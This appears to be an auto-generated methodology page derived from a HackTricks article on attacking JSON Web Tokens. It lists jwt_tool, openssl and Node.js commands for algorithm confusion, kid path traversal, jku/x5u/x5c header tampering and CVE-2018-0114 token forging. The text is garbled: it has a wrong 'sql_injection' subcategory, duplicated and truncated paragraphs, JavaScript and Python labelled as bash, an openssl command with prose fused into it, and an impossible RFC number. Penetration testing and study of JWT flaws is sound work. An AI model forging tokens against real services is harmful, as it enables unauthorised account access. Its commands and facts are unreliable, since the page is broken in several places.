# JWT Vulnerabilities (Json Web Tokens)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-439E07B72BEE3246`
> Repository: shishirsub10/hacktricks
> Original path: pentesting-web/hacking-jwt-json-web-tokens.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/hacking-jwt-json-web-tokens.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

An optional header claim known as kid is utilized for identifying a specific key, which becomes particularly vital in environments where multiple keys exist for token signature verification. This claim assists in selecting the appropriate key to verify a token's signature.

## Concept

An optional header claim known as kid is utilized for identifying a specific key, which becomes particularly vital in environments where multiple keys exist for token signature verification. This claim assists in selecting the appropriate key to verify a token's signature.

## Objective

{% embed url="https://www.iana.org/assignments/jwt/jwt.xhtml#claims" %}

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Quick Wins
- Quick Wins** (command 2)
- Change the algorithm RS256(asymmetric) to HS256(symmetric) (CVE-2016-5431/CVE-2016-10555)
- Path Traversal with "kid"

## Tools

burpsuite, python, file, openssl, pycryptodome

## Phases

### analysis: **Quick Wins**

Run jwt\_tool with mode All Tests! and wait for green lines If you are lucky the tool will find some case where the web application is incorrectly checking the JWT: Then, you can search the request in your proxy or dump the used JWT for that request using jwt\_ tool: You can also use the Burp Extension SignSaboteur to launch JWT attacks from Burp.

```bash
python3 jwt_tool.py -M at \
    -t "https://api.example.com/api/v1/user/76bab5dd-9307-ab04-8123-fda81234245" \
    -rh "Authorization: Bearer eyJhbG..."
```

### analysis: **Quick Wins** (command 2)

Run jwt\_tool with mode All Tests! and wait for green lines If you are lucky the tool will find some case where the web application is incorrectly checking the JWT: Then, you can search the request in your proxy or dump the used JWT for that request using jwt\_ tool: You can also use the Burp Extension SignSaboteur to launch JWT attacks from Burp.

```bash
python3 jwt_tool.py -Q "jwttool_706649b802c9f5e41052062a3787b291"
```

### analysis: Change the algorithm RS256(asymmetric) to HS256(symmetric) (CVE-2016-5431/CVE-2016-10555)

The algorithm HS256 uses the secret key to sign and verify each message.\ The algorithm RS256 uses the private key to sign the message and uses the public key for authentication. If you change the algorithm from RS256 to HS256, the back end code uses the public key as the secret key and then uses the HS256 algorithm to verify the signature. Then, using the public key and changing RS256 to HS256 we could create a valid signature. You can retrieve the certificate of the web server executing this:

```bash
openssl s_client -connect example.com:443 2>&1  certificatechain.pem #For this attack you can use the JOSEPH Burp extension. In the Repeater, select the JWS tab and select the Key confusion attack. Load the PEM, Update the request and send it. (This extension allows you to send the "non" algorithm attack also). It is also recommended to use the tool jwt_tool with the option 2 as the previous Burp Extension does not always works well.
openssl x509 -pubkey -in certificatechain.pem -noout > pubkey.pem
```

### analysis: Path Traversal with "kid"

The kid claim might also be exploited to navigate through the file system, potentially allowing the selection of an arbitrary file. It's feasible to test for connectivity or execute Server-Side Request Forgery (SSRF) attacks by altering the kid value to target specific files or services. Tampering with the JWT to change the kid value while retaining the original signature can be achieved using the -T flag in jwt\_tool, as demonstrated below: By targeting files with predictable content, it's poss

```bash
python3 jwt_tool.py  -I -hc kid -hv "../../dev/null" -S hs256 -p ""
```

### analysis: jku

jku stands for JWK Set URL.\ If the token uses a “jku” Header claim then check out the provided URL. This should point to a URL containing the JWKS file that holds the Public Key for verifying the token. Tamper the token to point the jku value to a web service you can monitor traffic for. First you need to create a new certificate with new private & public keys Then you can use for example jwt.io to create the new JWT with the created public and private keys and pointing the parameter jku to the

```bash
openssl genrsa -out keypair.pem 2048
openssl rsa -in keypair.pem -pubout -out publickey.crt
openssl pkcs8 -topk8 -inform PEM -outform PEM -nocrypt -in keypair.pem -out pkcs8.key
```

### analysis: jku (command 2)

jku stands for JWK Set URL.\ If the token uses a “jku” Header claim then check out the provided URL. This should point to a URL containing the JWKS file that holds the Public Key for verifying the token. Tamper the token to point the jku value to a web service you can monitor traffic for. First you need to create a new certificate with new private & public keys Then you can use for example jwt.io to create the new JWT with the created public and private keys and pointing the parameter jku to the

```bash
from Crypto.PublicKey import RSA
fp = open("publickey.crt", "r")
key = RSA.importKey(fp.read())
fp.close()
print("n:", hex(key.n))
print("e:", hex(key.e))
```

### analysis: x5u

X.509 URL. A URI pointing to a set of X.509 (a certificate format standard) public certificates encoded in PEM form. The first certificate in the set must be the one used to sign this JWT. The subsequent certificates each sign the previous one, thus completing the certificate chain. X.509 is defined in RFC 52807 . Transport security is required to transfer the certificates. Try to change this header to an URL under your control and check if any request is received. In that case you could tamper

```bash
openssl req -x509 -nodes -days 365 -newkey rsa:2048 -keyout attacker.key -out attacker.crt
openssl x509 -pubkey -noout -in attacker.crt > publicKey.pem
```

### analysis: x5c

This parameter may contain the certificate in base64: If the attacker generates a self-signed certificate and creates a forged token using the corresponding private key and replace the "x5c" parameter’s value with the newly generatedcertificate and modifies the other parameters, namely n, e and x5t then essentially the forgedtoken would get accepted by the server.

```bash
openssl req -x509 -nodes -days 365 -newkey rsa:2048 -keyout attacker.key -outattacker.crt
openssl x509 -in attacker.crt -text
```

### analysis: Embedded Public Key (CVE-2018-0114)

If the JWT has embedded a public key like in the following scenario: Using the following nodejs script it's possible to generate a public key from that data: It's possible to generate a new private/public key, embeded the new public key inside the token and use it to generate a new signature: You can obtain the "n" and "e" using this nodejs script: Finally, using the public and private key and the new "n" and "e" values you can use jwt.io to forge a new valid JWT with any information.

```bash
const NodeRSA = require('node-rsa');
const fs = require('fs');
n ="​ANQ3hoFoDxGQMhYOAc6CHmzz6_Z20hiP1Nvl1IN6phLwBj5gLei3e4e-DDmdwQ1zOueacCun0DkX1gMtTTX36jR8CnoBRBUTmNsQ7zaL3jIU4iXeYGuy7WPZ_TQEuAO1ogVQudn2zTXEiQeh-58tuPeTVpKmqZdS3Mpum3l72GHBbqggo_1h3cyvW4j3QM49YbV35aHV3WbwZJXPzWcDoEnCM4EwnqJiKeSpxvaClxQ5nQo3h2WdnV03C5WuLWaBNhDfC_HItdcaZ3pjImAjo4jkkej6mW3eXqtmDX39uZUyvwBzreMWh6uOu9W0DMdGBbfNNWcaR5tSZEGGj2divE8"​;
e = "AQAB";
const key = new NodeRSA();
var importedKey = key.importKey({n: Buffer.from(n, 'base64'),e: Buffer.from(e, 'base64'),}, 'components-public');
console.log(importedKey.exportKey("public"));
```

### analysis: Embedded Public Key (CVE-2018-0114) (command 2)

If the JWT has embedded a public key like in the following scenario: Using the following nodejs script it's possible to generate a public key from that data: It's possible to generate a new private/public key, embeded the new public key inside the token and use it to generate a new signature: You can obtain the "n" and "e" using this nodejs script: Finally, using the public and private key and the new "n" and "e" values you can use jwt.io to forge a new valid JWT with any information.

```bash
openssl genrsa -out keypair.pem 2048
openssl rsa -in keypair.pem -pubout -out publickey.crt
openssl pkcs8 -topk8 -inform PEM -outform PEM -nocrypt -in keypair.pem -out pkcs8.key
```

### analysis: Embedded Public Key (CVE-2018-0114) (command 3)

If the JWT has embedded a public key like in the following scenario: Using the following nodejs script it's possible to generate a public key from that data: It's possible to generate a new private/public key, embeded the new public key inside the token and use it to generate a new signature: You can obtain the "n" and "e" using this nodejs script: Finally, using the public and private key and the new "n" and "e" values you can use jwt.io to forge a new valid JWT with any information.

```bash
const NodeRSA = require('node-rsa');
const fs = require('fs');
keyPair = fs.readFileSync("keypair.pem");
const key = new NodeRSA(keyPair);
const publicComponents = key.exportKey('components-public');
console.log('Parameter n: ', publicComponents.n.toString("hex"));
console.log('Parameter e: ', publicComponents.e.toString(16));
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `pentesting-web/hacking-jwt-json-web-tokens.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/hacking-jwt-json-web-tokens.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
